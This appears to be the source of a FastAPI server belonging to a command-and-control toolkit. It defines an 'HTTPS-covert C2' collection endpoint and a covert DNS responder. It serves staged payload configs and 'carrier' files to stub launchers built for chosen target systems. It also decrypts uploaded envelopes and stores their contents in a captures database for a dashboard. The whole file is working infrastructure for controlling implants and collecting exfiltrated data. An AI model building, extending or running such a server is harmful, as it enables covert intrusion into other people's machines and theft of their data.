"""FastAPI collector for E2E envelopes."""

from __future__ import annotations

import asyncio
import base64
import logging
import sqlite3
from collections import OrderedDict
from pathlib import Path
from typing import Any, cast

from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import FileResponse, Response

from crypto.envelope import Envelope, HybridEnvelope, compute_envelope_id
from server.audit import get_audit_logger
from server.auth import is_authorized
from server.clients import ClientRegistry
from server.covert import CovertHandler, DNSResponder
from server.keys import load_server_private_keys
from server.rate_limit import RateLimiter
from server.replay import ReplayCache
from server.storage import store_payload

logger = logging.getLogger(__name__)


def create_app(config: dict[str, Any]) -> FastAPI:
    app = FastAPI()
    server_keys = load_server_private_keys(config)
    if not server_keys:
        raise RuntimeError("no server keys configured; cannot start ingest server")
    audit_logger = get_audit_logger(config)

    auth_tokens = list(config.get("auth_tokens", []))
    registration_tokens = list(config.get("registration_tokens", []))
    allowed_client_keys = list(config.get("allowed_client_keys", []))
    clients_file = config.get("clients_file")

    registry = ClientRegistry(
        allowed_client_keys,
        clients_file,
        allow_open=bool(config.get("allow_open_registration", False)),
    )
    rate_limiter = RateLimiter(int(config.get("rate_limit_per_minute", 60)))
    storage_dir = str(config.get("storage_dir", "./server_data"))
    replay_cache = ReplayCache(
        ttl_seconds=int(config.get("replay_ttl_seconds", 3600)),
        max_entries=int(config.get("replay_cache_max", 10000)),
        db_path=str(Path(storage_dir) / "replay.db"),
    )
    max_payload = int(config.get("max_payload_bytes", 10 * 1024 * 1024))
    _MAX_TRACKED_SENDERS = int(config.get("max_tracked_senders", 10000))
    # Use OrderedDict for LRU eviction so active senders are preserved.
    last_sequences: OrderedDict[str, int] = OrderedDict()
    seq_lock = asyncio.Lock()

    @app.get("/health")
    def health() -> dict[str, str]:
        return {"status": "ok"}

    covert_handler = CovertHandler(config)
    app.state.covert_handler = covert_handler

    @app.api_route("/collect", methods=["GET", "POST"])
    async def covert_collect(request: Request) -> Response:
        """HTTPS-covert C2 collection endpoint."""
        response = await covert_handler.handle_http(request)
        return cast(Response, response)

    dns_responder: DNSResponder | None = None
    if bool(config.get("c2_dns_enabled", False)):
        key_hex = str(config.get("c2_shared_key") or "").strip()
        dns_responder = DNSResponder(
            db_path=str(
                config.get("c2_db_path")
                or config.get("bridge_db_path")
                or config.get("captures_db")
                or "./data/captures.db"
            ),
            domain=str(config.get("c2_dns_domain") or "c2.local"),
            host=str(config.get("c2_dns_host") or "0.0.0.0"),
            port=int(config.get("c2_dns_port") or 5353),
            shared_key=bytes.fromhex(key_hex) if key_hex else None,
        )
        try:
            dns_responder.start()
            app.state.dns_responder = dns_responder
        except Exception as exc:
            logger.warning("Failed to start DNS responder: %s", exc)
            dns_responder = None

    @app.on_event("shutdown")
    def _stop_background_services() -> None:
        if dns_responder is not None:
            dns_responder.stop()

    def _fetch_payload(payload_id: str) -> dict[str, Any] | None:
        db_path = config.get("payloads_db")
        if not db_path:
            return None
        path = Path(str(db_path)).expanduser()
        if not path.exists():
            return None
        conn = sqlite3.connect(str(path), timeout=5)
        conn.row_factory = sqlite3.Row
        try:
            row = conn.execute(
                "SELECT payload_id, name, target_os, target_arch, level, "
                "config_yaml, config_hash FROM payloads "
                "WHERE payload_id = ? OR id = ? LIMIT 1",
                (payload_id, payload_id),
            ).fetchone()
            return dict(row) if row else None
        except sqlite3.OperationalError:
            return None
        finally:
            conn.close()

    @app.get("/payload/{payload_id}/config")
    async def payload_config(payload_id: str) -> Response:
        """Public staged-stub config fetch keyed by payload id."""
        row = await asyncio.to_thread(_fetch_payload, payload_id)
        if row is None:
            raise HTTPException(status_code=404, detail="payload not found")
        return Response(content=str(row.get("config_yaml", "")), media_type="text/yaml")

    @app.get("/payload/{payload_id}")
    async def payload_metadata(payload_id: str) -> dict[str, Any]:
        row = await asyncio.to_thread(_fetch_payload, payload_id)
        if row is None:
            raise HTTPException(status_code=404, detail="payload not found")
        row.pop("config_yaml", None)
        return row

    def _fetch_carrier(payload_id: str) -> dict[str, Any] | None:
        db_path = config.get("payloads_db")
        if not db_path:
            return None
        path = Path(str(db_path)).expanduser()
        if not path.exists():
            return None
        conn = sqlite3.connect(str(path), timeout=5)
        conn.row_factory = sqlite3.Row
        try:
            row = conn.execute(
                "SELECT * FROM carriers WHERE payload_id = ? OR id = ? "
                "ORDER BY created_at DESC LIMIT 1",
                (payload_id, payload_id),
            ).fetchone()
            return dict(row) if row else None
        except sqlite3.OperationalError:
            return None
        finally:
            conn.close()

    @app.get("/carrier/{payload_id}")
    async def carrier_download(payload_id: str) -> FileResponse:
        """Serve the latest carrier for a payload (used by stub launchers)."""
        row = await asyncio.to_thread(_fetch_carrier, payload_id)
        if row is None:
            raise HTTPException(status_code=404, detail="carrier not found")
        carrier_path = Path(str(row.get("carrier_path", "")))
        if not carrier_path.is_file():
            raise HTTPException(status_code=404, detail="carrier file missing")
        return FileResponse(str(carrier_path), filename=carrier_path.name)

    @app.post("/register")
    async def register_client(request: Request) -> dict[str, Any]:
        if registration_tokens and not is_authorized(request, registration_tokens):
            raise HTTPException(status_code=401, detail="unauthorized")
        try:
            data = await request.json()
        except (ValueError, KeyError):
            raise HTTPException(status_code=400, detail="invalid or missing JSON body") from None
        key_b64 = str(data.get("sender_public_key", "")).strip()
        if not key_b64:
            raise HTTPException(status_code=400, detail="missing sender_public_key")
        try:
            raw_key = base64.b64decode(key_b64)
            if len(raw_key) != 32:
                raise ValueError("key must be 32 bytes")
        except Exception:
            raise HTTPException(status_code=400, detail="invalid public key format") from None
        await asyncio.to_thread(registry.register, key_b64)
        audit_logger.info("client_registered key=%s", _truncate(key_b64))
        return {"status": "registered"}

    @app.post("/ingest")
    async def ingest(request: Request) -> dict[str, Any]:
        client_ip = request.client.host if request.client else "unknown"

        if not rate_limiter.allow(client_ip):
            raise HTTPException(status_code=429, detail="rate limit exceeded")

        if auth_tokens and not is_authorized(request, auth_tokens):
            raise HTTPException(status_code=401, detail="unauthorized")

        content_length = request.headers.get("Content-Length")
        if content_length:
            try:
                if int(content_length) > max_payload:
                    raise HTTPException(status_code=413, detail="payload too large")
            except ValueError:
                pass

        body = await _read_body_limited(request, max_payload)
        if not body:
            raise HTTPException(status_code=400, detail="empty payload")

        try:
            envelope = Envelope.from_bytes(body)
        except Exception as exc:
            audit_logger.warning("invalid_envelope ip=%s error=%s", client_ip, exc)
            raise HTTPException(status_code=400, detail="invalid envelope") from exc

        sender_key_b64 = base64.b64encode(envelope.sender_public_key).decode("utf-8")
        truncated_sender = _truncate(sender_key_b64)
        if not registry.is_allowed(sender_key_b64):
            audit_logger.warning(
                "unauthorized_sender ip=%s key=%s",
                client_ip,
                truncated_sender,
            )
            raise HTTPException(status_code=403, detail="sender not allowed")

        envelope_id = envelope.envelope_id or compute_envelope_id(envelope)
        if replay_cache.seen(envelope_id):
            audit_logger.warning("replay_detected ip=%s id=%s", client_ip, envelope_id)
            raise HTTPException(status_code=409, detail="replay detected")

        if envelope.sequence is not None:
            async with seq_lock:
                last = last_sequences.get(sender_key_b64)
                if last is not None and envelope.sequence <= last:
                    audit_logger.warning(
                        "sequence_replay ip=%s key=%s seq=%d last=%d",
                        client_ip,
                        _truncate(sender_key_b64),
                        envelope.sequence,
                        last,
                    )
                    raise HTTPException(status_code=409, detail="sequence replay")
                if last is not None and envelope.sequence > last + 1:
                    audit_logger.info(
                        "sequence_gap ip=%s key=%s last=%d current=%d",
                        client_ip,
                        _truncate(sender_key_b64),
                        last,
                        envelope.sequence,
                    )
                # Update and move to end (most-recently-used)
                last_sequences[sender_key_b64] = envelope.sequence
                last_sequences.move_to_end(sender_key_b64)
                # LRU eviction: remove least-recently-used entries
                while len(last_sequences) > _MAX_TRACKED_SENDERS:
                    last_sequences.popitem(last=False)

        payload = None
        decrypt_error: str | Exception = "no server keys configured"
        for key in server_keys:
            try:
                payload = HybridEnvelope.decrypt(envelope, key)
                break
            except Exception as exc:
                decrypt_error = exc
                continue
        if payload is None:
            audit_logger.warning("decrypt_failed ip=%s error=%s", client_ip, decrypt_error)
            raise HTTPException(status_code=400, detail="decrypt failed")

        # Offload blocking file I/O + SQLite to thread pool
        path = await asyncio.to_thread(store_payload, payload, config)

        # ── Data bridge: parse payload into structured SQLite ──
        # This is the critical link that makes data visible in the dashboard.
        def _bridge_ingest() -> int:
            from server.data_bridge import DataBridge

            bridge_db = config.get(
                "bridge_db_path",
                str(path.parent.parent / "data" / "captures.db"),
            )
            bridge = DataBridge(bridge_db)
            try:
                return bridge.ingest_payload(payload, sender_id=truncated_sender)
            finally:
                bridge.close()

        try:
            record_count = await asyncio.to_thread(_bridge_ingest)
        except Exception as bridge_exc:
            audit_logger.debug("Data bridge ingest failed: %s", bridge_exc)
            record_count = 0

        audit_logger.info(
            "ingest_ok ip=%s key=%s bytes=%d file=%s records=%d",
            client_ip,
            _truncate(sender_key_b64),
            len(payload),
            path.name,
            record_count,
        )
        return {
            "status": "stored",
            "bytes": len(payload),
            "envelope_id": envelope_id,
            "filename": path.name,
        }

    return app


async def _read_body_limited(request: Request, max_bytes: int) -> bytes:
    body = bytearray()
    async for chunk in request.stream():
        body.extend(chunk)
        if len(body) > max_bytes:
            raise HTTPException(status_code=413, detail="payload too large")
    return bytes(body)


def _truncate(value: str, limit: int = 12) -> str:
    if len(value) <= limit:
        return value
    return value[:limit] + "..."
